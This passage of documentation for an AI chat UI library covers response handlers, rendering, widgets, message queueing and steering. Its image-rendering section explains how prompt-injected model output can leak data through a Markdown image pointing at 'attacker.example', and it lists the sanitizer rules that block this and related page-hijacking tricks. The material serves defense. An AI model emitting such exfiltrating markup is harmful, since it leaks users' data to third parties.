    public static ChatResponseHandlerResult Deferred();
    public static ChatResponseHandlerResult Streaming(IAsyncEnumerable<ChatResponseUpdate> stream);
}
```

- **Streaming** — The hub immediately iterates `ResponseStream` and pushes updates to the client via SignalR.
- **Deferred** — The hub saves the user prompt and completes the request. The response arrives later (e.g., via a webhook callback). This is common for live-agent handoff scenarios.

## Error Handling

### Session Not Found

When `FindAsync()` returns `null`, the hub sends a localized error to the client and stops processing. No exception is thrown — this is a normal flow when sessions expire or are deleted.

### Completion Failures

If the AI provider throws during completion (e.g., rate limit, timeout, network error), the orchestrator catches the exception and the hub sends an error notification to the client:

```csharp
try
{
    await foreach (var update in result.ResponseStream)
    {
        await Clients.Caller.ReceiveMessage(update);
    }
}
catch (Exception ex)
{
    logger.LogError(ex, "Error streaming response for session {SessionId}", session.SessionId);
    await Clients.Caller.ReceiveError("An error occurred while processing your message.");
}
```

:::warning
The user's prompt is saved **before** the completion call. If completion fails, the prompt remains in history. This is intentional — it preserves the conversation state so the user can retry.
:::

### Handler Not Found

If `IChatResponseHandlerResolver.Resolve()` cannot find a handler matching `session.ResponseHandlerName`, it falls back to the default AI handler. If no handlers are registered at all, an error is returned to the client.

### Profile Not Found

When the requested AI profile does not exist or the user lacks permission, the hub returns a "profile not found" error without creating a session.

## Example: Transferring a Conversation

A response handler can transfer a conversation to a different handler mid-session:

```csharp
public sealed class EscalationHandler : IChatResponseHandler
{
    public string Name => "escalation";

    public async Task<ChatResponseHandlerResult> HandleAsync(
        ChatResponseHandlerContext context,
        CancellationToken cancellationToken)
    {
        // Transfer to live agent system
        context.Interaction.ResponseHandlerName = "live-agent";
        return ChatResponseHandlerResult.Transferred();
    }
}
```

## Rich Content Rendering

The bundled chat UI components (`ai-chat.js` and `chat-interaction.js`) support rendering rich content beyond plain text.

### Image Generation

When an image-capable deployment is configured (e.g., a DALL-E model), the `GenerateImageTool` produces image URLs that the chat UI renders inline. No additional client-side libraries are required — generated images are displayed automatically using standard `<img>` tags.

### Which images the chat draws

A Markdown image in an answer makes the browser fetch its address on its own, and text the model was tricked into
writing, or read out of a document, can put what it knows in that address
(`![](https://attacker.example/pixel?data=...)`). So the chat only draws an image that comes from the page's own
origin, from a host in `allowedImageHosts`, or that is a `data:` or same-origin `blob:` image, which makes no request.
Any other image is shown as a plain link the visitor must choose to follow. Raw `<img>` tags in an answer follow the same
rule.

`allowedImageHosts` is a chat config option of both `ai-chat.js` and `chat-interaction.js`: an array of host names,
where `images.example.com` matches that host and `*.example.com` matches its subdomains (not the bare domain). It is
empty by default, which means same-origin only. Figures served by this host (`/ai/documents/{id}/figures/{figureId}`)
are same-origin and need no entry.

The same rule covers everything else in an answer's HTML that makes the browser fetch an address without a click:
`<video>`, `<audio>`, `<source>`, `<track>`, `<input>`, SVG and MathML, the `poster`, `background` and `srcset` attributes,
and any `style` that is more than plain declarations (so no `url()`, `image-set()` or CSS escape). Those are removed,
not allowlisted. An allowed host that redirects to another site is still followed by the browser, so list only hosts you
trust to serve images and not to redirect.

```js
window.coreAIChatManager().initialize({
    // ...
    allowedImageHosts: ['images.example.com', '*.cdn.example.com']
});
```

### What an answer cannot carry

The chat scripts start a chat from any element added to the page that carries a chat configuration
(`data-coreai-chat-config`, `data-coreai-chat-app-element-selector`, `data-chat-interaction-config`), and a chat's Vue
template is that configuration's `messageTemplate`, which Vue compiles. An answer is text a model wrote from whatever it
was given, so it must not be able to write such an element. Two guards keep it from starting a chat:

- The sanitizer that cleans an answer (`CoreAIImages.sanitize`) removes every `data-coreai-*` and
  `data-chat-interaction-*` attribute, and every `id`. The one `id` it keeps is the canvas id the chat writes for a chart
  (`chat_chart_N`, `ci_chart_N`), which the chart is drawn into by id.
- The auto-start skips an element that is inside a rendered message, or inside an element a chat is mounted on. The second
  rule does not depend on the message template, so a host's own template is covered. A custom client that watches the
  page for chat configurations should ask `window.CoreAIChatSurface.isInsideRenderedMessage(element)` before it starts
  one, and call `window.CoreAIChatSurface.registerRoot(element)` for the element it mounts a chat on.

An answer is also kept away from the page's own controls:

- Its `style` keeps only size, spacing, text and color properties (`width`, `height` and their `min-`/`max-` forms,
  `margin` and `padding` without negative values, `display`, `text-align`, `vertical-align`, `white-space`, `word-break`,
  `overflow-wrap`, `color`, `background-color`, `font-size`, `font-weight`, `font-style`, `line-height`,
  `text-decoration`). Nothing that positions, moves, hides or stacks an element survives, so an answer cannot lay an
  invisible element over the page to take the user's next click. The chat sets `position: relative` on a chart container
  itself, when it draws the chart.
- It cannot point at another element by id (`for`, `form`, `formaction`, `list`, `popovertarget`,
  `popovertargetaction`, `commandfor`, `command` are removed), its form controls carry no `name`, its buttons are
  `type="button"` and a task-list checkbox stays disabled, so it cannot press, submit or join a form of the page.
- It cannot forge the approval buttons of a tool call (`data-agui-*` is removed), and the chat answers an approval only
  from the `<button>` it rendered in that tool call's approval row.
- A script that reads the page's own controls (settings inputs, tool checkboxes, prompt template cards) should read them
  through `window.CoreAIChatSurface.queryPageElements(selector)` (or `queryPageElement`), which leaves out anything inside
  a rendered message. The chat-interaction scripts and the shared settings pane do, so a look-alike control in an answer
  is never saved as the user's setting.

### Interactive Charts

The `GenerateChartTool` returns [Chart.js](https://www.chartjs.org/) configuration objects that the chat UI can render as interactive charts. To enable chart rendering, include the Chart.js library on your page:

```html
<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>
```

When Chart.js is loaded, chart responses are rendered as interactive `<canvas>` elements. When Chart.js is **not** loaded, the raw JSON is displayed instead and a warning is logged to the browser console so you know chart rendering is available.

:::tip
Both tools are registered automatically by the orchestration pipeline and listed under [Built-in System Tools](../orchestration/index.md#built-in-system-tools).
:::

### Figures from a Knowledge Base

A search over a [File data source](../data-sources/file.md) can return a figure — a chart, a diagram, a photograph — among its hits. The model is not given the figure's address. It is given a **short label**, `[fig:1]`, `[fig:2]`, numbered from one within the turn, and writes that label where the picture belongs in its answer. The host turns the label into the picture.

| Step | What happens |
|------|-------------|
| **Retrieval** | Renders each figure among the hits under its label, and registers an `AICompletionReference` for every figure the host can serve, keyed by **the marker text itself** (`"[fig:1]"`), carrying `IsImage = true`, `Link` (the absolute address the host serves the picture from) and `Title` (the caption, used as the image's alt text) |
| **The model** | Writes `[fig:1]` where the picture belongs. Nothing else — it is never handed an address to copy |
| **The client** | Receives that map as `references` and, for each marker whose reference is an image with a link, substitutes the markdown image `![Title](Link)` — **before** the markdown is parsed and **before** citations are processed |
| **The renderer** | Parses the substituted markdown through the existing image renderer, so a knowledge base figure keeps the same thumbnail, download button and size cap as a generated image |

This is the mechanism `[doc:n]` citations already use — a reference registered under the literal marker the model writes, resolved by the client against the message text — and `[chart:{...}]` is the same idea with its payload carried inline instead of in the reference map.

**Why a label and not the address.** A figure's address ends in an opaque identifier: a hash of the document it came from, the article within it, and the figure within that. Asking a language model to reproduce one verbatim asks for the one thing it does not do. It reproduces the identifier's *shape* and substitutes plausible ordinals, so a turn that retrieved three figures of an article cites a fourth that was never in the results, and a genuine gap in the numbering is filled in as readily as it is left alone. Every address invented that way looks exactly like a working one and resolves to nothing, and the reader gets a broken image inside an otherwise correct answer. The label exists so that the model never types an address at all: it copies a marker too short to get subtly wrong, and the host — which owns every address it serves — supplies the rest.

**A marker that resolves to nothing stays as text.** A `[fig:N]` with no matching reference, or one whose reference is not a servable image, is left exactly as the model wrote it and is never rendered as an image that cannot load. A figure the host has no servable address for is never registered as an image in the first place, so the answer describes it rather than pointing at a picture that was never there.

### Stacked Image Carousel

When a response shows two or more pictures one after another — slide previews, spreadsheet previews, before/after comparisons, or any run of images separated only by whitespace — the chat UI stacks them into a single carousel instead of rendering each one at full size. A single picture on a line of its own, such as the preview of a one-page document or one sheet, is shown the same way as a stack of one: it gets the caption (`1 / 1 · report.pdf — page 1 of 1`) and the size control, without the pager. The current picture sits in front with its neighbours fanned out behind it; the reader moves between them by swiping, clicking a picture behind, using the arrows or dots, or pressing the arrow keys while the carousel has focus. An S / M / L control beside the caption lets the reader pick small, medium or large previews; the choice applies to every carousel on the page and is remembered in the browser. A picture written mid-sentence keeps its place in the text.

The carousel is shared by every chat surface (AI Chat sessions, Chat Interactions and the chat widget) and is optional. Load `chat-image-carousel.js` and `chat-image-carousel.css` alongside the chat scripts to enable it; without them, pictures render as before.

```html
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/chat-image-carousel.min.css" />
<script src="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/chat-image-carousel.min.js"></script>
```

#### Using the carousel in your own UI

The carousel does not depend on the bundled chat widgets, so a custom chat UI can reuse it. Render each picture with the same markup the bundled renderers produce, then pass the sanitized message HTML through `CoreAIChatImageCarousel.stackAdjacentImages` before inserting it into the page:

```html
<span class="generated-image-container">
    <img src="https://example.com/slide-1.svg" alt="Slide 1" class="img-thumbnail" />
    <a href="https://example.com/slide-1.svg" download="Slide 1" class="ai-download-image">Download</a>
</span>
```

```js
const html = DOMPurify.sanitize(marked.parse(markdown));

messageElement.innerHTML = window.CoreAIChatImageCarousel
    ? window.CoreAIChatImageCarousel.stackAdjacentImages(html)
    : html;
```

`stackAdjacentImages` returns the input string unchanged when it finds no run of two or more pictures and no picture on a line of its own. Swiping, clicking, keyboard navigation and the S / M / L size picker are wired once on the document, so carousels inserted later — including on every chunk of a streamed response — work without further setup.

## Client-Side Assets

The JavaScript and CSS files that power the chat UIs are published as an npm package:

```bash
npm install @crestapps/ai-chat-ui
```

After installing, copy the files from `node_modules/@crestapps/ai-chat-ui/dist/` into your web application's static assets folder.

### Via CDN

All assets are also available through [jsDelivr](https://www.jsdelivr.com/) — no install required:

```html
<!-- CSS -->
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/chat-widget.min.css" />
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/document-drop-zone.min.css" />

<!-- JavaScript -->
<script src="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/ai-chat.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui/dist/document-drop-zone.min.js"></script>
```

:::tip
Pin a specific version in production by appending `@<version>` after the package name, e.g.
`https://cdn.jsdelivr.net/npm/@crestapps/ai-chat-ui@1.0.0/dist/ai-chat.min.js`
:::

### Package Contents

| File | Description |
|------|-------------|
| `ai-chat.js` / `.min.js` | AI Chat widget — sessions, uploads, streaming, full chat UI |
| `chat-interaction.js` / `.min.js` | Chat Interaction widget — lighter standalone chat experience |
| `chat-queue.js` / `.min.js` | [Queues the messages](#messages-sent-while-the-ai-answers) the user sends while the AI answers (optional) |
| `chat-image-carousel.js` / `.min.js` | Stacks a run of images in one response into a swipeable carousel (optional) |
| `document-drop-zone.js` / `.min.js` | Drag-and-drop file upload component |
| `technical-name-generator.js` / `.min.js` | Auto-generates URL-safe technical names from display names |
| `chat-widget.css` / `.min.css` | Styles for the floating AI Chat widget |
| `chat-image-carousel.css` / `.min.css` | Styles for the stacked image carousel |
| `document-drop-zone.css` / `.min.css` | Styles for the document drop-zone component |

Each JavaScript and CSS file also ships with a companion `.map` source map file (e.g. `ai-chat.js.map`, `chat-widget.css.map`). Source maps are generated for both the dev and minified builds and are included in the `dist/` folder and npm package exports.

### Required Client-Side Dependencies

Both widgets require the following libraries to be loaded on the page **before** the widget script:

| Library | Purpose | CDN Example |
|---------|---------|-------------|
| [Vue 3](https://vuejs.org/) | Reactive UI | `https://cdn.jsdelivr.net/npm/vue@3/dist/vue.global.prod.js` |
| [marked](https://marked.js.org/) | Markdown rendering | `https://cdn.jsdelivr.net/npm/marked/marked.min.js` |
| [DOMPurify](https://github.com/cure53/DOMPurify) | HTML sanitization | `https://cdn.jsdelivr.net/npm/dompurify@3/dist/purify.min.js` |
| [SignalR](https://learn.microsoft.com/aspnet/core/signalr/) | Real-time messaging | `https://cdn.jsdelivr.net/npm/@microsoft/signalr/dist/browser/signalr.min.js` |

### Optional Dependencies

| Library | Purpose | CDN Example |
|---------|---------|-------------|
| [Chart.js](https://www.chartjs.org/) | Interactive chart rendering | `https://cdn.jsdelivr.net/npm/chart.js@4/dist/chart.umd.min.js` |
| [highlight.js](https://highlightjs.org/) | Code syntax highlighting | `https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.11.1/highlight.min.js` |
| [Font Awesome 7](https://fontawesome.com/) | Message action icons and brand icons such as Claude; works with either the CSS/webfont include or the SVG+JS bundle | `https://cdn.jsdelivr.net/npm/@fortawesome/fontawesome-free@7/css/all.min.css` |

### Declarative initialization with data attributes

The shared chat scripts auto-initialize from matching `data-*` attributes, so hosts can render markup and load the asset without extra bootstrap code.

The declarative script surface now uses the universal `coreai` prefix for chat and widget attributes.

```html
<div
  class="chat-page-shell"
  data-coreai-chat-signalr-hub-url="/hubs/ai-chat"
  data-coreai-chat-app-element-selector="#chat-app"
  data-coreai-chat-container-element-selector="#chat-container"
  data-coreai-chat-input-element-selector="#chat-input"
  data-coreai-chat-send-button-element-selector="#send-btn"
  data-coreai-chat-placeholder-element-selector="#chat-placeholder"
  data-coreai-chat-messages="[]"
  data-coreai-chat-mode="TextInput">
  ...
</div>
```

Floating widgets use the same pattern with `data-coreai-chat-widget-*` attributes plus the shared `data-coreai-chat-*` chat attributes on the shell element, while Chat Interactions use `data-chat-interaction-config`, `data-chat-interaction-settings-config`, and `data-chat-interaction-document-manager-config`. The document drop zone can be declared with `data-document-drop-zone-file-input` and `data-document-drop-zone-browse-button`.

### Widget layout behavior

The AI Chat widget supports draggable and resizable floating shells through dedicated widget `data-*` attributes. These behaviors are enabled by default for widgets, persist the user-selected position and size in `localStorage`, and can be turned off per host if needed.

```html
<div
  id="ai-chat-admin-widget-shell"
  data-coreai-chat-widget-container-selector="#widget-panel"
  data-coreai-chat-widget-state-name="support-chat"
  data-coreai-chat-widget-toggle-button-selector="#widget-toggle"
  data-coreai-chat-widget-reset-size-button-selector="#widget-reset-size"
  data-coreai-chat-widget-enable-dragging="true"
  data-coreai-chat-widget-enable-resizing="true"
  data-coreai-chat-widget-persist-layout="true">
  ...
</div>
```

When `enableDragging` is on, both the widget window and its floating toggle button can be repositioned. When `enableResizing` is on, the widget can be resized from the browser resize handle and the optional reset-size button can restore the default dimensions. Set either flag to `false` to opt out for a specific host.

### Widget display mode

The widget can be shown in one of two styles, chosen with `data-coreai-chat-widget-display-mode` on the shell element (or `widget.displayMode` in a JSON config):

| Value | What it does |
|-------|--------------|
| `floating` (default) | A small window floats above the page next to its toggle button. It can be dragged and resized as described above. |
| `offcanvas` | A full-height panel docks to the edge of the screen, which leaves much more room for the conversation. The toggle button stays in its corner and is hidden while the panel is open; the panel's close button closes it. |

```html
<div
  id="ai-chat-admin-widget-shell"
  data-coreai-chat-widget-container-selector="#widget-panel"
  data-coreai-chat-widget-state-name="support-chat"
  data-coreai-chat-widget-toggle-button-selector="#widget-toggle"
  data-coreai-chat-widget-display-mode="offcanvas"
  data-coreai-chat-widget-offcanvas-placement="end">
  ...
</div>
```

An offcanvas panel docks to the `end` of the screen by default: the right edge in a left-to-right page and the left edge in a right-to-left one. Set `data-coreai-chat-widget-offcanvas-placement="start"` (or `widget.offcanvasPlacement`) to dock it to the other edge. It does not overlay a backdrop, so the page behind it stays usable.

The panel is `420px` wide by default; set the `--ai-widget-offcanvas-width` CSS custom property to change that. When `enableResizing` is on, users can drag the panel's inner edge (or focus it and use the arrow keys) to make it wider or narrower, and the reset-size button restores the default width. Dragging is turned off in this mode because the panel stays on its edge. With `persistLayout` on, the chosen width is remembered in `localStorage` separately from the floating window's size and position, so switching between the two modes never mixes their layouts. On screens narrower than `576px` the panel takes the full width.

The MVC and Blazor sample hosts expose this as **Settings > Admin widget > Display style**.

### Message box size

The message box starts at one line and grows with the message, whether it is typed, pasted or dictated. It stops at `12rem` or 30% of the height of the window, whichever is less, and scrolls from there. It is one line again once the message is sent. A user at the end of the conversation keeps seeing the end while the box grows; a page with a script of its own gets this from `CoreAIChatSurface.keepEndInView(container)` in `chat-markers.js`.

The widget does this for a `<textarea>` inside `.ai-chat-widget-input`. On a page of your own, give the `<textarea>` the class `ai-chat-input` and load `ai-chat.css`:

```html
<div class="d-flex align-items-end gap-2">
  <textarea id="chat-input" class="form-control ai-chat-input" rows="1"></textarea>
  <button type="button" id="send-btn" class="btn btn-primary">Send</button>
</div>
```

To let the box grow further, set a `max-height` of your own on it.

This is CSS alone (`field-sizing: content`), which needs Chrome or Edge 123, Safari 26.2 or Firefox 152. In an older browser the box keeps the height of its `rows`: a page's box can still be dragged larger, and the widget's scrolls.

### Messages sent while the AI answers

Load `chat-queue.js` before `ai-chat.js` or `chat-interaction.js`, and the user can go on typing while the AI answers. The styles are part of `ai-chat.css` and `chat-widget.css`.

```html
<script src="~/_content/CrestApps.AI.Resources/scripts/chat-queue.js"></script>
<script src="~/_content/CrestApps.AI.Resources/scripts/ai-chat.js"></script>
```

**The queue.** Enter, or the **Add to the queue** button that shows while there is text, puts the message on a card between the conversation and the message box. The send button stays the Stop button. When an answer is complete, the oldest card is sent as a normal message, and so on until the queue is empty. The user can edit or remove a card.

The queue waits when the answer:

- asks for a tool approval, or for the result of a client tool. It goes on once the user has answered and the turn is complete.
- goes on on another page. The cards move there with the user, and are sent after that answer.
- was stopped by the user, failed, or was refused. The queue is then paused until the user sends a message or clicks **Send now**.

Nothing is sent from the queue during a voice conversation.

**After a reload.** The answer goes on on the server, and the page shows that it is being written. The same goes for a page that changes in place, such as a Blazor page: the chat ends when its element leaves the page, and the next one goes on with the answer and the cards. Stop and **Send now** work on it as before. The cards are kept in `sessionStorage`, and are sent once that answer is complete. They are paused instead when the queue was paused before the reload, when the answer failed or was cut off, when the message before them never reached the server, and when the page was left more than two minutes ago and the answer has ended. A new chat gets its id with its first answer. When the page is reloaded before that, the cards wait, paused, in the new chat that opens, for up to 30 seconds after the page was left. A copy of the tab gets the cards too, but only the tab they were written in sends them by itself. See [Runs whose page is gone](ag-ui.md#runs-whose-page-is-gone) for how long an answer goes on.

What the user was typing when the page went away, such as when the assistant opened another page, is back in the message box once the server has loaded the chat, and a card they were changing is still open. The text is kept in `sessionStorage` under the rules of the cards: it stays with its chat, and the text of a new chat without an id is kept for up to 30 seconds.

**Send now** on a card delivers that message at once, and the other cards keep their order:

| What the AI does | What Send now does |
| --- | --- |
| Works through tool calls | The message joins the running answer at the next step (it *steers* the answer). The AI keeps the work it has done and takes the new direction. The card says **Sending at the next step** until then. |
| Writes its answer | The answer stops, and the message starts a new turn. |
| Works through tool calls, but cannot be steered (see below) | The answer stops, and the message starts a new turn. |
| Nothing, because the queue is paused | The message is sent. |
| Talks in a voice conversation | The voice conversation ends, and the message is sent. |
| Is opening another page | The answer stops when it is still being written, and the message is sent from the page that opens. When no page opens after all, it is sent from this one: after about two seconds, or after 30 when the browser had started to leave the page. |

A message that was to join an answer is sent once, whatever happens. When the answer ends, asks for an approval or opens another page before its next step, the message is sent as the next turn, ahead of the other cards. When the user clicks Stop first, it goes back to the front of the queue. When the prompt security check or the rate limit refuses it, the answer goes on and the card shows why.

**A stopped answer is kept.** What the AI had written when the user stopped it, or when no page showed the chat for too long, is checked like any other answer, saved with `IsStopped` set, and shown with "This answer was stopped before it was finished." The model sees it, and the tool calls that were done, in the next turns. It is also told which calls were still running and may have run in part, so it checks before it makes one again. Nothing is saved when the answer had no text and no such tool call yet, or when the check takes longer than 15 seconds.

#### What a host does

- Load `chat-queue.js`. Without it the chat takes one message at a time, as before. A chat in `singleResponseMode` has no queue either.
- Set `data-stop-icon` and `data-start-icon` on the send button, so it looks like a Stop button while the AI answers.
- Send `isStopped` with the messages the page renders, and with a message template of your own, show it:

  ```html
  <div v-if="message.isStopped" class="ai-chat-message-stopped">{{ stoppedLabel }}</div>
  ```

- To translate the texts, set `stoppedLabel` and `queueLabels` in the chat's config. `queueLabels` takes any of `list`, `queued`, `waiting`, `steering`, `settling`, `next`, `refused`, `sendNow`, `sendNowDescription`, `edit`, `remove`, `save`, `cancel`, `showMore`, `showLess`, `add` and `paused`.

#### Which answers can be steered

| The answer comes from | Send now during tool calls |
| --- | --- |
| The default orchestrator, with any provider built on `NamedAICompletionClient` (OpenAI, Azure AI Inference, Ollama) | Steers |
| The default orchestrator with Azure OpenAI, on Chat Completions and on the Responses API | Steers |
| The Claude orchestrator | Steers |
| The Copilot orchestrator | Stops and sends. The Copilot SDK runs the tools itself, and its answer reaches the chat in one piece. |
| The text-only stream of the AI chat (`protocol: 'legacy'`, `SendMessage`) | Stops and sends |
| A run over HTTP (`MapAGUIChat`), or a custom response handler with a loop of its own | Not supported |

Only the assistant's own steps take a message. When the assistant works with an agent, the message waits until that agent is done.

:::warning
A message that steers must reach the server that runs the answer, on the connection that started it. The messages wait in the memory of that server. SignalR keeps a connection on one server, so this works with several servers too, but another server or another connection cannot steer the answer. Then **Send now** stops the answer and sends the message.
:::

A client of your own can call the same methods of `AIChatHubCore` and `ChatInteractionHubBase`:

| Method | Returns |
| --- | --- |
| `SteerRun(sessionId, steerId, text)` | A `SteerRunResult`. `isAccepted` says whether the answer took the message. `errorMessage` says why it is refused. With neither, send the message as a new turn. `steerId` is an id your client chooses. |
| `WithdrawSteer(sessionId, steerId)` | Takes back an accepted message, for when the user stops the answer. `true` means it is already part of the conversation, `false` means it never will be, and you can send it. |

`SteerRun` checks the caller, the prompt and the rate limit as a normal message does. In an AG-UI run, the [events](ag-ui.md#the-events) `crestapps.steer_applied` and `crestapps.steer_not_applied` say what became of each accepted message. In Chat Interactions, `AppliedSteers` and `NotAppliedSteerIds` of `CompletionPartialMessage` do.

The answer is saved in the order the model saw it: the first part of the answer with its tool calls, the user's message, and the rest of the answer as a new message. Each part passes the output checks.

#### Steer a chat client of your own

A completion client or an orchestrator that builds its own pipeline adds `UseTurnSteering()` right after the function-invoking client, and calls `ClaimTurnSteering` before each streaming request:

```csharp
var client = new ChatClientBuilder(innerClient)
    .UseFunctionInvocation()
    .UseTurnSteering()
    .Build(services);

client.ClaimTurnSteering(chatOptions);
```

Without these, **Send now** stops the answer and sends the message.

### Loading a long history in pages

A widget starts again on every page. By default it loads the whole session each time, with the input and the result of every tool call, so each page gets slower as the conversation gets longer. Set `data-coreai-chat-message-count` (or `messageCount` in a JSON config) to load that many messages at a time, the newest ones first:

```html
<div
  data-coreai-chat-widget-container-selector="#widget-panel"
  data-coreai-chat-message-count="10"
  ...>
</div>
```

With a number from 1 to 100:

- The chat opens with about that many messages, and loads about as many older ones each time the user scrolls up, or with **Load earlier messages** at the top. It can load up to twice as many at a time, to start at a message of the user. A badge at the top of the chat says so while they load. It has the color of the widget's header (`--ai-widget-primary`).
- A widget that is closed joins its session but loads no message until the user opens it. A run that goes on from the page before is the exception: it loads them right away.
- A finished tool call comes with its name, title and state. Its input and result are loaded when the user opens its card, and stay in the browser until the page goes away. The newest turn comes with its details, up to 32,768 characters, and so do calls that wait for an approval.

The setting works for a chat on its own page as well. The MVC and Blazor sample hosts expose it as **Settings > Admin widget > Messages loaded at a time**.

A host with its own message template must key the messages with `messageKey(message)`, so that what is drawn in a message, such as a chart, stays when older messages are added above it:

```html
<div v-for="(message, index) in messages" :key="messageKey(message)" class="ai-chat-message-item">
```

The labels are `earlierMessagesLabel`, `loadingMessagesLabel`, `loadingEarlierMessagesLabel`, `messagesFailedLabel`, `aguiLoadingDetailsLabel` and `aguiDetailsFailedLabel` in the chat's config.

A client of your own can call the same methods of `AIChatHubCore`:

| Method | Returns |
| --- | --- |
| `LoadRecentMessages(sessionId, messageCount)` | An `AIChatSessionMessagePage` with the newest messages, and whether there are earlier ones. Joins the session. |
| `LoadEarlierMessages(sessionId, beforeMessageId, messageCount)` | The page before a message the client has. |
| `GetToolCallDetails(sessionId, messageId, callId)` | The input and the result of a tool call that is listed in the message's `toolCallsWithoutDetails`. |
| `JoinSession(sessionId)` | `true` when the caller joined the session, without loading any message. |
| `WatchAnswer(sessionId)` | `true` while an answer is being written whose page is gone. Asking keeps it going. |
| `StopAnswer(sessionId)` | Nothing. Stops such an answer, and saves what it had. |

`LoadSession(sessionId)` still sends the whole session. All of them check the caller in `FindAccessibleSessionAsync` and make what they send of a message in `CreateSessionMessage`. A hub can override both, for example to send no tool calls to visitors.

### Keep the widget's state across page loads

The widget remembers in `localStorage` whether it was open, and with `persistLayout` on, its size and position. On the next page it comes back that way before the browser first paints the page, not closed and then opening once the chat has loaded. How the widget looks only needs its markup and that storage, so `ai-chat-widget.js` restores it the moment its markup is parsed. The chat itself still starts once the page has loaded.

For that, load `ai-chat-widget.js` in the `<head>`. It has no dependencies until the chat starts, so the rest of the chat scripts can stay at the end of the page:

```html
<head>
  <script src="/_content/CrestApps.AI.Resources/scripts/ai-chat-widget.js"></script>
</head>
```

Loaded later, the script restores the widgets already in the page as soon as it runs. Keep `visibility:hidden` on the widget's shell element in that case: the script shows the shell once the widget is in its saved state.

The offcanvas panel slides in only when the user opens it, never when a page load restores it.

While an offcanvas panel is open, the page root says which edge it covers and how wide it is, so the page can make room for it with CSS alone, from the first paint on:

| On `<html>` | Value |
|-------------|-------|
| `data-ai-chat-widget-offcanvas` | `end` or `start`, while the panel is open; removed when it closes. |
| `--ai-chat-widget-offcanvas-inset` | The panel's width in pixels, updated as the user resizes it. |

```css
@media (min-width: 768px) {
  html[data-ai-chat-widget-offcanvas="end"] body {
    padding-inline-end: var(--ai-chat-widget-offcanvas-inset, 0px);
  }

  html[data-ai-chat-widget-offcanvas="start"] body {
    padding-inline-start: var(--ai-chat-widget-offcanvas-inset, 0px);
  }
}
```

The MVC sample host loads the script in its layout's `<head>` and uses the CSS above.

### Assistant name and avatar

A chat surface can show who the assistant is. Two optional settings change the look of assistant messages; leave
them out and the chat looks as it always has, with the robot icon and the `assistantLabel` text.

| Setting | Data attribute | What it does |
|---------|----------------|--------------|
| `assistantLabel` | `data-coreai-chat-assistant-label` | The name shown on assistant messages and on the typing indicator. |
| `assistantAvatarUrl` | `data-coreai-chat-assistant-avatar-url` | An image shown as a small round avatar in place of the robot icon. It pulses while a reply streams. |

Chat Interactions take the same two settings as properties of `data-chat-interaction-config`. A message that sets
its own `appearance` keeps that look instead of the avatar. Custom message templates show the avatar by calling
`getAssistantAvatarUrl(message)`; custom typing indicator templates can use the `{{ assistantIcon }}` and
`{{ assistantLabel }}` tokens.

The values usually come from the [persona](./ai-personas.md) the profile or interaction links to.
`ResolveChatAssistantDisplayAsync` returns them as an `AIChatAssistantDisplay`. Call it on the `IServiceProvider` so a
host without the persona feature simply gets the default look:

```csharp
var display = await services.ResolveChatAssistantDisplayAsync(profile);
```

```cshtml
<div data-coreai-chat-assistant-label="@display.GetAssistantLabel("Assistant")"
     data-coreai-chat-assistant-avatar-url="@display.AvatarUrl">
```

### Text-to-Speech Play Icon

When a text-to-speech (TTS) deployment is configured, each completed assistant message shows a play icon that reads the message aloud via server-side speech synthesis. Clicking the icon calls `SynthesizeSpeech` on the SignalR hub, which streams audio chunks back to the client and plays them as MP3. While audio is active, the icon switches to pause, the action buttons stay anchored at the bottom-right of the message just above the divider, and starting playback on a different message automatically stops the current player.

To enable this feature, set `data-coreai-chat-text-to-speech-enabled="true"` and optionally `data-coreai-chat-tts-voice-name="alloy"` on the chat or widget shell element.

The play icon appears on completed assistant messages when a TTS deployment is available on the server. In Conversation mode, the per-message playback icon is hidden so the live voice exchange is not interrupted by manual playback controls.

### Copy confirmation feedback

Assistant-message copy buttons now briefly switch to a green success checkmark before returning to the normal copy icon, giving users immediate confirmation that the response was copied.
